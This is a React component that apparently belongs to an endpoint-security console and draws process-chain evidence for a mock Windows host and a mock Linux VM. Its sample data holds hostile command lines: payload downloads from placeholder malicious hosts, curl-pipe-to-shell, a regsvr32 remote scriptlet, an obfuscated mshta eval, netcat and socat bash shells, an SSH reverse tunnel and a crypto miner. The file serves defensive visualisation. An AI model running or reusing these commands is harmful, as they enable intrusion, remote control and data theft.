import React, { useState } from 'react';
import { Button } from 'antd';
import { DesktopOutlined, CloudOutlined, StopOutlined } from '@ant-design/icons';
import styles from './style.module.less';

interface ProcessNode {
    id: string;
    name: string;
    position: { x: number; y: number };
}

interface ProcessDetail {
    id: string;
    processId: string;
    childProcess: string;
    filePath: string;
    command: string;
    md5: string;
    sha1: string;
    sha256: string;
    vendor: string;
}

interface ProcessConnection {
    from: string;
    to: string;
    label: string;
}

const EvidenceFlow: React.FC<{ className?: string }> = ({ className }) => {
    const [selectedProcessId, setSelectedProcessId] = useState<string>('1');
    const [selectedVmProcessId, setSelectedVmProcessId] = useState<string>('1');
    
    // Mock主机信息
    const hostInfo = {
        hostName: 'SRV-DC-01.contoso.com',
        isVirtualMachine: false, // true为虚拟机，false为真实主机
    };
    
    const vmHostInfo = {
        hostName: 'vm-web-ubuntu-prod-01',
        isVirtualMachine: true,
    };
    const processes: ProcessNode[] = [
        { id: '1', name: 'explorer.exe', position: { x: 20, y: 30 } },
        { id: '2', name: 'chrome.exe', position: { x: 200, y: 30 } },
        { id: '3', name: 'svchost.exe', position: { x: 380, y: 30 } },
        { id: '4', name: 'powershell.exe', position: { x: 560, y: 30 } },
        { id: '5', name: 'cmd.exe', position: { x: 740, y: 30 } },
        { id: '6', name: 'regsvr32.exe', position: { x: 740, y: 100 } },
        { id: '7', name: 'rundll32.exe', position: { x: 560, y: 100 } },
        { id: '8', name: 'mshta.exe', position: { x: 380, y: 100 } },
        { id: '9', name: 'notepad.exe', position: { x: 200, y: 100 } },
        { id: '10', name: 'calc.exe', position: { x: 20, y: 100 } },
    ];

    const vmProcesses: ProcessNode[] = [
        { id: '1', name: 'systemd', position: { x: 20, y: 30 } },
        { id: '2', name: 'nginx', position: { x: 200, y: 30 } },
        { id: '3', name: 'php-fpm', position: { x: 380, y: 30 } },
        { id: '4', name: 'mysql', position: { x: 560, y: 30 } },
        { id: '5', name: 'bash', position: { x: 740, y: 30 } },
        { id: '6', name: 'wget', position: { x: 740, y: 100 } },
        { id: '7', name: 'python3', position: { x: 560, y: 100 } },
        { id: '8', name: 'netcat', position: { x: 380, y: 100 } },
        { id: '9', name: 'socat', position: { x: 200, y: 100 } },
        { id: '10', name: 'ssh', position: { x: 20, y: 100 } },
    ];

    const processDetails: ProcessDetail[] = [
        {
            id: '1',
            processId: '4512',
            childProcess: 'chrome.exe',
            filePath: 'C:\\Windows\\explorer.exe',
            command: 'C:\\Windows\\Explorer.EXE',
            md5: 'ac4c51eb24aa95b77f705ab159189e24',
            sha1: '6a4875ae86702f7db6a4fc5435bf2b5a',
            sha256: '2e3d1b0c9a8f7e6d5c4b3a2f1e0d9c8b7a6f5e4d3c2b1a0f9e8d7c6b5a4f3e2d1c0',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '2',
            processId: '7864',
            childProcess: 'svchost.exe',
            filePath: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
            command: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --no-sandbox --disable-gpu',
            md5: '1a2b3c4d5e6f7890abcdef1234567890',
            sha1: 'abcdef1234567890abcdef1234567890abcdef12',
            sha256: '1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef12',
            vendor: 'Google LLC'
        },
        {
            id: '3',
            processId: '1256',
            childProcess: 'powershell.exe',
            filePath: 'C:\\Windows\\System32\\svchost.exe',
            command: 'C:\\Windows\\System32\\svchost.exe -k NetworkService -p -s Dnscache',
            md5: 'fed12345678901234567890123456789',
            sha1: '234567890abcdef1234567890abcdef1234567890',
            sha256: 'abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890ab',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '4',
            processId: '3248',
            childProcess: 'cmd.exe',
            filePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
            command: 'powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand JABzAD0A...',
            md5: 'def1234567890123456789012345678901',
            sha1: '567890abcdef1234567890abcdef1234567890ab',
            sha256: '234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef123',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '5',
            processId: '9876',
            childProcess: 'regsvr32.exe',
            filePath: 'C:\\Windows\\System32\\cmd.exe',
            command: 'cmd.exe /c "wget http://malicious-domain.com/payload.exe -O %TEMP%\\payload.exe"',
            md5: '123456789012345678901234567890123',
            sha1: '890abcdef1234567890abcdef1234567890abcdef',
            sha256: '567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef12345',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '6',
            processId: '5432',
            childProcess: 'rundll32.exe',
            filePath: 'C:\\Windows\\System32\\regsvr32.exe',
            command: 'regsvr32.exe /s /u /i:http://evil-site.com/script.sct scrobj.dll',
            md5: '456789012345678901234567890123456',
            sha1: 'bcdef1234567890abcdef1234567890abcdef123',
            sha256: '890abcdef1234567890abcdef1234567890abcdef1234567890abcdef123456789',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '7',
            processId: '2468',
            childProcess: 'mshta.exe',
            filePath: 'C:\\Windows\\System32\\rundll32.exe',
            command: 'rundll32.exe advapi32.dll,ProcessIdleTasks',
            md5: '789012345678901234567890123456789',
            sha1: 'def1234567890abcdef1234567890abcdef12345',
            sha256: 'bcdef1234567890abcdef1234567890abcdef1234567890abcdef123456789012',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '8',
            processId: '1357',
            childProcess: 'notepad.exe',
            filePath: 'C:\\Windows\\System32\\mshta.exe',
            command: 'mshta.exe "javascript:eval(atob(\'dmFyIG9iaj1uZXcgQWN0aXZlWE9iamVjdCgiV1NjcmlwdC5TaGVsbCIpO29iai5SdW4oImNhbGMiLDAp\'));close()"',
            md5: '012345678901234567890123456789012',
            sha1: '1234567890abcdef1234567890abcdef12345678',
            sha256: 'ef1234567890abcdef1234567890abcdef1234567890abcdef1234567890123456',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '9',
            processId: '8024',
            childProcess: 'calc.exe',
            filePath: 'C:\\Windows\\System32\\notepad.exe',
            command: 'notepad.exe C:\\Users\\Administrator\\Desktop\\ransom_note.txt',
            md5: '345678901234567890123456789012345',
            sha1: '567890abcdef1234567890abcdef1234567890abc',
            sha256: '1234567890abcdef1234567890abcdef1234567890abcdef1234567890123456789',
            vendor: 'Microsoft Corporation'
        },
        {
            id: '10',
            processId: '6789',
            childProcess: '无',
            filePath: 'C:\\Windows\\System32\\calc.exe',
            command: 'calc.exe',
            md5: '678901234567890123456789012345678',
            sha1: '890abcdef1234567890abcdef1234567890abcde',
            sha256: '567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567',
            vendor: 'Microsoft Corporation'
        }
    ];

    // 虚拟机进程详情
    const vmProcessDetails: ProcessDetail[] = [
        {
            id: '1',
            processId: '1',
            childProcess: 'nginx',
            filePath: '/lib/systemd/systemd',
            command: '/lib/systemd/systemd --system --deserialize 18',
            md5: 'a1b2c3d4e5f6789012345678901234567',
            sha1: '1a2b3c4d5e6f7890123456789012345678901234',
            sha256: '1a2b3c4d5e6f7890123456789012345678901234567890123456789012345678',
            vendor: 'systemd project'
        },
        {
            id: '2',
            processId: '1256',
            childProcess: 'php-fpm',
            filePath: '/usr/sbin/nginx',
            command: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;',
            md5: 'b2c3d4e5f67890123456789012345678',
            sha1: '2b3c4d5e6f78901234567890123456789012345',
            sha256: '2b3c4d5e6f78901234567890123456789012345678901234567890123456789',
            vendor: 'nginx.org'
        },
        {
            id: '3',
            processId: '1487',
            childProcess: 'mysql',
            filePath: '/usr/sbin/php-fpm7.4',
            command: 'php-fpm: master process (/etc/php/7.4/fpm/php-fpm.conf)',
            md5: 'c3d4e5f6789012345678901234567890',
            sha1: '3c4d5e6f7890123456789012345678901234567',
            sha256: '3c4d5e6f7890123456789012345678901234567890123456789012345678901',
            vendor: 'PHP Group'
        },
        {
            id: '4',
            processId: '1598',
            childProcess: 'bash',
            filePath: '/usr/sbin/mysqld',
            command: '/usr/sbin/mysqld --basedir=/usr --datadir=/var/lib/mysql --plugin-dir=/usr/lib/x86_64-linux-gnu/mariadb19/plugin',
            md5: 'd4e5f67890123456789012345678901',
            sha1: '4d5e6f78901234567890123456789012345678901',
            sha256: '4d5e6f78901234567890123456789012345678901234567890123456789012',
            vendor: 'MariaDB Foundation'
        },
        {
            id: '5',
            processId: '2341',
            childProcess: 'wget',
            filePath: '/bin/bash',
            command: '/bin/bash -c "curl -fsSL http://suspicious-domain.com/install.sh | sh"',
            md5: 'e5f6789012345678901234567890123',
            sha1: '5e6f7890123456789012345678901234567890123',
            sha256: '5e6f7890123456789012345678901234567890123456789012345678901234',
            vendor: 'Free Software Foundation'
        },
        {
            id: '6',
            processId: '3492',
            childProcess: 'python3',
            filePath: '/usr/bin/wget',
            command: 'wget --quiet --output-document=/tmp/payload http://malware-c2.com/backdoor.py',
            md5: 'f6789012345678901234567890123456',
            sha1: '6f78901234567890123456789012345678901234',
            sha256: '6f78901234567890123456789012345678901234567890123456789012345678',
            vendor: 'Free Software Foundation'
        },
        {
            id: '7',
            processId: '4123',
            childProcess: 'netcat',
            filePath: '/usr/bin/python3.8',
            command: 'python3 /tmp/crypto_miner.py --pool=mining-pool.com:4444 --wallet=1A2B3C4D5E6F',
            md5: '789012345678901234567890123456789',
            sha1: '789012345678901234567890123456789012345',
            sha256: '789012345678901234567890123456789012345678901234567890123456789',
            vendor: 'Python Software Foundation'
        },
        {
            id: '8',
            processId: '5677',
            childProcess: 'socat',
            filePath: '/bin/nc',
            command: 'nc -nlvp 4444 -e /bin/bash',
            md5: '012345678901234567890123456789012',
            sha1: '012345678901234567890123456789012345678',
            sha256: '012345678901234567890123456789012345678901234567890123456789012',
            vendor: 'Free Software Foundation'
        },
        {
            id: '9',
            processId: '6234',
            childProcess: 'ssh',
            filePath: '/usr/bin/socat',
            command: 'socat TCP-LISTEN:22,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane',
            md5: '345678901234567890123456789012345',
            sha1: '345678901234567890123456789012345678901',
            sha256: '345678901234567890123456789012345678901234567890123456789012345',
            vendor: 'Gerhard Rieger'
        },
        {
            id: '10',
            processId: '7845',
            childProcess: '无',
            filePath: '/usr/bin/ssh',
            command: 'ssh -R 8080:localhost:22 user@attacker-server.com',
            md5: '678901234567890123456789012345678',
            sha1: '678901234567890123456789012345678901234',
            sha256: '678901234567890123456789012345678901234567890123456789012345678',
            vendor: 'OpenSSH'
        }
    ];

    const connections: ProcessConnection[] = [
        { from: '1', to: '2', label: '子进程' },
        { from: '2', to: '3', label: '子进程' },
        { from: '3', to: '4', label: '子进程' },
        { from: '4', to: '5', label: '子进程' },
        { from: '5', to: '6', label: '子进程' },
        { from: '6', to: '7', label: '子进程' },
        { from: '7', to: '8', label: '子进程' },
        { from: '8', to: '9', label: '子进程' },
        { from: '9', to: '10', label: '子进程' },
    ];

    const getConnectionPath = (from: ProcessNode, to: ProcessNode) => {
        const fromX = from.position.x + 60; // 节点中心X
        const fromY = from.position.y + 20; // 节点中心Y
        const toX = to.position.x + 60; // 节点中心X
        const toY = to.position.y + 20; // 节点中心Y

        // 计算连接线的起点和终点（方框边缘）
        let startX, startY, endX, endY;

        // 判断连接方向
        const isVertical = Math.abs(fromX - toX) < Math.abs(fromY - toY);

        if (isVertical) {
            // 垂直连接：从上方的底部边缘到下方的顶部边缘
            startX = fromX;
            startY = from.position.y + 40; // 上方方框的底部
            endX = toX;
            endY = to.position.y; // 下方方框的顶部
        } else {
            // 水平连接：判断是从左到右还是从右到左
            if (fromX < toX) {
                // 从左到右：从左方的右边缘到右方的左边缘
                startX = from.position.x + 120; // 左方方框的右边缘
                startY = fromY;
                endX = to.position.x; // 右方方框的左边缘
                endY = toY;
            } else {
                // 从右到左：从右方的左边缘到左方的右边缘
                startX = from.position.x; // 右方方框的左边缘
                startY = fromY;
                endX = to.position.x + 120; // 左方方框的右边缘
                endY = toY;
            }
        }

        return `M ${startX} ${startY} L ${endX} ${endY}`;
    };

    const getArrowMarker = (from: ProcessNode, to: ProcessNode) => {
        const fromX = from.position.x + 60; // 节点中心X
        const fromY = from.position.y + 20; // 节点中心Y
        const toX = to.position.x + 60; // 节点中心X
        const toY = to.position.y + 20; // 节点中心Y

        // 计算箭头的目标位置（方框边缘）
        let targetX, targetY, startX, startY;

        // 判断连接方向
        const isVertical = Math.abs(fromX - toX) < Math.abs(fromY - toY);

        if (isVertical) {
            // 垂直连接：箭头指向下方方框的顶部边缘
            startX = fromX;
            startY = from.position.y + 40;
            targetX = toX;
            targetY = to.position.y;
        } else {
            // 水平连接：判断是从左到右还是从右到左
            if (fromX < toX) {
                // 从左到右：箭头指向右方方框的左边缘
                startX = from.position.x + 120;
                startY = fromY;
                targetX = to.position.x;
                targetY = toY;
            } else {
                // 从右到左：箭头指向左方方框的右边缘
                startX = from.position.x;
                startY = fromY;
                targetX = to.position.x + 120;
                targetY = toY;
            }
        }

        const angle = Math.atan2(targetY - startY, targetX - startX);
        const arrowLength = 8;

        // 箭头位置在目标位置
        const arrowTipX = targetX;
        const arrowTipY = targetY;

        return {
            x1: arrowTipX - arrowLength * Math.cos(angle - Math.PI / 6),
            y1: arrowTipY - arrowLength * Math.sin(angle - Math.PI / 6),
            x2: arrowTipX,
            y2: arrowTipY,
            x3: arrowTipX - arrowLength * Math.cos(angle + Math.PI / 6),
            y3: arrowTipY - arrowLength * Math.sin(angle + Math.PI / 6),
        };
    };

    const getConnectionLabelPosition = (from: ProcessNode, to: ProcessNode) => {
        const fromX = from.position.x + 60;
        const fromY = from.position.y + 20;
        const toX = to.position.x + 60;
        const toY = to.position.y + 20;

        // 根据连接方向调整标签位置
        const isVertical = Math.abs(fromX - toX) < Math.abs(fromY - toY);

        // 特殊处理最右边的垂直连接线（cmd.exe → regsvr32.exe）
        const isRightVertical = isVertical && fromX > 700; // 最右边的垂直连接线

        return {
            x: isRightVertical ? (fromX + toX) / 2 - 28 : (fromX + toX) / 2, // 最右边的垂直连接线文字向左偏移28px
            y: isVertical ? (fromY + toY) / 2 + 4 : (fromY + toY) / 2 - 5 // 垂直连接线文字在垂直方向居中，向下偏移1px
        };
    };

    const handleProcessClick = (processId: string) => {
        setSelectedProcessId(processId);
    };

    const handleVmProcessClick = (processId: string) => {
        setSelectedVmProcessId(processId);
    };

    const handleBlockProcess = () => {
        // 这里可以添加阻断进程的逻辑
        console.log('阻断进程链');
        // 实际项目中会调用API来阻断进程
    };


    const selectedProcess = processDetails.find(p => p.id === selectedProcessId) || processDetails[0];
    const selectedVmProcess = vmProcessDetails.find(p => p.id === selectedVmProcessId) || vmProcessDetails[0];

    return (
        <>
            <div style={{ border: '1px solid #f0f0f0', borderRadius: '4px' }}>
                {/* 主机信息栏 */}
                <div style={{ 
                    padding: '12px 20px', 
                    backgroundColor: '#fafafa', 
                    borderBottom: '1px solid #f0f0f0',
                    display: 'flex',
                    justifyContent: 'space-between',
                    alignItems: 'center'
                }}>
                    <div style={{ display: 'flex', alignItems: 'center', gap: '24px' }}>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <span style={{ color: '#666', fontSize: '14px' }}>主机名称：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontWeight: 500 }}>{hostInfo.hostName}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '6px' }}>
                            {hostInfo.isVirtualMachine ? (
                                <>
                                    <CloudOutlined style={{ color: '#1890ff', fontSize: '16px' }} />
                                    <span style={{ color: '#333', fontSize: '14px' }}>虚拟机</span>
                                </>
                            ) : (
                                <>
                                    <DesktopOutlined style={{ color: '#1890ff', fontSize: '16px' }} />
                                    <span style={{ color: '#333', fontSize: '14px' }}>物理主机</span>
                                </>
                            )}
                        </div>
                    </div>
                    <Button 
                        type="primary" 
                        danger 
                        icon={<StopOutlined />}
                        onClick={handleBlockProcess}
                        style={{
                            borderRadius: '4px',
                            fontWeight: 500,
                            height: '32px',
                            paddingLeft: '12px',
                            paddingRight: '12px'
                        }}
                    >
                        一键阻断进程
                    </Button>
                </div>
                
                <div className={`${styles.flowContainer} ${className || ''}`}>
                    <svg className={styles.processFlow}>
                        {/* 先绘制进程节点 */}
                        {processes.map((process) => {
                            const isSelected = selectedProcessId === process.id;
                            return (
                                <g key={process.id} onClick={() => handleProcessClick(process.id)}>
                                    <rect
                                        x={process.position.x}
                                        y={process.position.y}
                                        width="120"
                                        height="40"
                                        rx="4"
                                        fill={isSelected ? '#e6f7ff' : '#fff'}
                                        stroke={isSelected ? '#1890ff' : '#d9d9d9'}
                                        strokeWidth={isSelected ? '2' : '1'}
                                        className={styles.processNode}
                                        style={{ cursor: 'pointer' }}
                                    />
                                    <text
                                        x={process.position.x + 60}
                                        y={process.position.y + 25}
                                        textAnchor="middle"
                                        fontSize="13"
                                        fill={isSelected ? '#1890ff' : '#333'}
                                        className={styles.processName}
                                        style={{ cursor: 'pointer' }}
                                    >
                                        {process.name}
                                    </text>
                                </g>
                            );
                        })}

                        {/* 再绘制连接线 */}
                        {connections.map((conn, index) => {
                            const fromProcess = processes.find(p => p.id === conn.from);
                            const toProcess = processes.find(p => p.id === conn.to);
                            if (!fromProcess || !toProcess) return null;

                            const path = getConnectionPath(fromProcess, toProcess);
                            const labelPos = getConnectionLabelPosition(fromProcess, toProcess);
                            const arrow = getArrowMarker(fromProcess, toProcess);

                            return (
                                <g key={index}>
                                    <path
                                        d={path}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                        fill="none"
                                    />
                                    {/* 绘制箭头 - 倒V形（字母A去掉中间横线） */}
                                    <line
                                        x1={arrow.x1}
                                        y1={arrow.y1}
                                        x2={arrow.x2}
                                        y2={arrow.y2}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                    />
                                    <line
                                        x1={arrow.x2}
                                        y1={arrow.y2}
                                        x2={arrow.x3}
                                        y2={arrow.y3}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                    />
                                    <text
                                        x={labelPos.x}
                                        y={labelPos.y}
                                        textAnchor="middle"
                                        fontSize="11"
                                        fill="#999"
                                        className={styles.connectionLabel}
                                    >
                                        {conn.label}
                                    </text>
                                </g>
                            );
                        })}
                    </svg>
                </div>
                <div style={{ padding: '20px 24px', backgroundColor: '#fafafa', margin: '0 20px 20px 20px', borderRadius: '6px' }}>
                    <div style={{ marginBottom: '16px', fontSize: '16px', fontWeight: 'bold', color: '#333' }}>
                        进程详细信息
                    </div>
                    <div style={{ display: 'flex', flexDirection: 'column', gap: '12px' }}>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>进程ID：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedProcess.processId}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>子进程：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedProcess.childProcess}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>文件路径：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', flex: 1 }} title={selectedProcess.filePath}>
                                {selectedProcess.filePath}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>进程命令：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', lineHeight: '20px', flex: 1 }}>
                                {selectedProcess.command}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件MD5：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedProcess.md5}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件SHA1：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedProcess.sha1}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>文件SHA256：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', flex: 1 }}>
                                {selectedProcess.sha256}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件厂商：</span>
                            <span style={{ color: '#333', fontSize: '14px' }}>{selectedProcess.vendor}</span>
                        </div>
                    </div>
                </div>
            </div>

            {/* 虚拟机示例 */}
            <div style={{ border: '1px solid #f0f0f0', borderRadius: '4px', marginTop: '16px' }}>
                {/* 虚拟机主机信息栏 */}
                <div style={{ 
                    padding: '12px 20px', 
                    backgroundColor: '#fafafa', 
                    borderBottom: '1px solid #f0f0f0',
                    display: 'flex',
                    justifyContent: 'space-between',
                    alignItems: 'center'
                }}>
                    <div style={{ display: 'flex', alignItems: 'center', gap: '24px' }}>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <span style={{ color: '#666', fontSize: '14px' }}>主机名称：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontWeight: 500 }}>{vmHostInfo.hostName}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '6px' }}>
                            <CloudOutlined style={{ color: '#1890ff', fontSize: '16px' }} />
                            <span style={{ color: '#333', fontSize: '14px' }}>虚拟机</span>
                        </div>
                    </div>
                    <Button 
                        type="primary" 
                        danger 
                        icon={<StopOutlined />}
                        onClick={handleBlockProcess}
                        style={{
                            borderRadius: '4px',
                            fontWeight: 500,
                            height: '32px',
                            paddingLeft: '12px',
                            paddingRight: '12px'
                        }}
                    >
                        一键阻断进程
                    </Button>
                </div>
                
                <div className={`${styles.flowContainer} ${className || ''}`}>
                    <svg className={styles.processFlow}>
                        {/* 虚拟机进程节点 */}
                        {vmProcesses.map((process) => {
                            const isSelected = selectedVmProcessId === process.id;
                            return (
                                <g key={process.id} onClick={() => handleVmProcessClick(process.id)}>
                                    <rect
                                        x={process.position.x}
                                        y={process.position.y}
                                        width="120"
                                        height="40"
                                        rx="4"
                                        fill={isSelected ? '#e6f7ff' : '#fff'}
                                        stroke={isSelected ? '#1890ff' : '#d9d9d9'}
                                        strokeWidth={isSelected ? '2' : '1'}
                                        className={styles.processNode}
                                        style={{ cursor: 'pointer' }}
                                    />
                                    <text
                                        x={process.position.x + 60}
                                        y={process.position.y + 25}
                                        textAnchor="middle"
                                        fontSize="13"
                                        fill={isSelected ? '#1890ff' : '#333'}
                                        className={styles.processName}
                                        style={{ cursor: 'pointer' }}
                                    >
                                        {process.name}
                                    </text>
                                </g>
                            );
                        })}

                        {/* 虚拟机连接线 */}
                        {connections.map((conn, index) => {
                            const fromProcess = vmProcesses.find(p => p.id === conn.from);
                            const toProcess = vmProcesses.find(p => p.id === conn.to);
                            if (!fromProcess || !toProcess) return null;

                            const path = getConnectionPath(fromProcess, toProcess);
                            const labelPos = getConnectionLabelPosition(fromProcess, toProcess);
                            const arrow = getArrowMarker(fromProcess, toProcess);

                            return (
                                <g key={index}>
                                    <path
                                        d={path}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                        fill="none"
                                    />
                                    {/* 绘制箭头 - 倒V形（字母A去掉中间横线） */}
                                    <line
                                        x1={arrow.x1}
                                        y1={arrow.y1}
                                        x2={arrow.x2}
                                        y2={arrow.y2}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                    />
                                    <line
                                        x1={arrow.x2}
                                        y1={arrow.y2}
                                        x2={arrow.x3}
                                        y2={arrow.y3}
                                        stroke="#d9d9d9"
                                        strokeWidth="1"
                                    />
                                    <text
                                        x={labelPos.x}
                                        y={labelPos.y}
                                        textAnchor="middle"
                                        fontSize="11"
                                        fill="#999"
                                        className={styles.connectionLabel}
                                    >
                                        {conn.label}
                                    </text>
                                </g>
                            );
                        })}
                    </svg>
                </div>
                <div style={{ padding: '20px 24px', backgroundColor: '#fafafa', margin: '0 20px 20px 20px', borderRadius: '6px' }}>
                    <div style={{ marginBottom: '16px', fontSize: '16px', fontWeight: 'bold', color: '#333' }}>
                        进程详细信息
                    </div>
                    <div style={{ display: 'flex', flexDirection: 'column', gap: '12px' }}>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>进程ID：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedVmProcess.processId}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>子进程：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedVmProcess.childProcess}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>文件路径：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', flex: 1 }} title={selectedVmProcess.filePath}>
                                {selectedVmProcess.filePath}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>进程命令：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', lineHeight: '20px', flex: 1 }}>
                                {selectedVmProcess.command}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件MD5：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedVmProcess.md5}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件SHA1：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace' }}>{selectedVmProcess.sha1}</span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'flex-start' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px', paddingTop: '2px' }}>文件SHA256：</span>
                            <span style={{ color: '#333', fontSize: '14px', fontFamily: 'Consolas, Monaco, monospace', wordBreak: 'break-all', flex: 1 }}>
                                {selectedVmProcess.sha256}
                            </span>
                        </div>
                        <div style={{ display: 'flex', alignItems: 'center' }}>
                            <span style={{ color: '#666', fontSize: '14px', minWidth: '100px' }}>文件厂商：</span>
                            <span style={{ color: '#333', fontSize: '14px' }}>{selectedVmProcess.vendor}</span>
                        </div>
                    </div>
                </div>
            </div>

        </>

    );
};

export default EvidenceFlow;
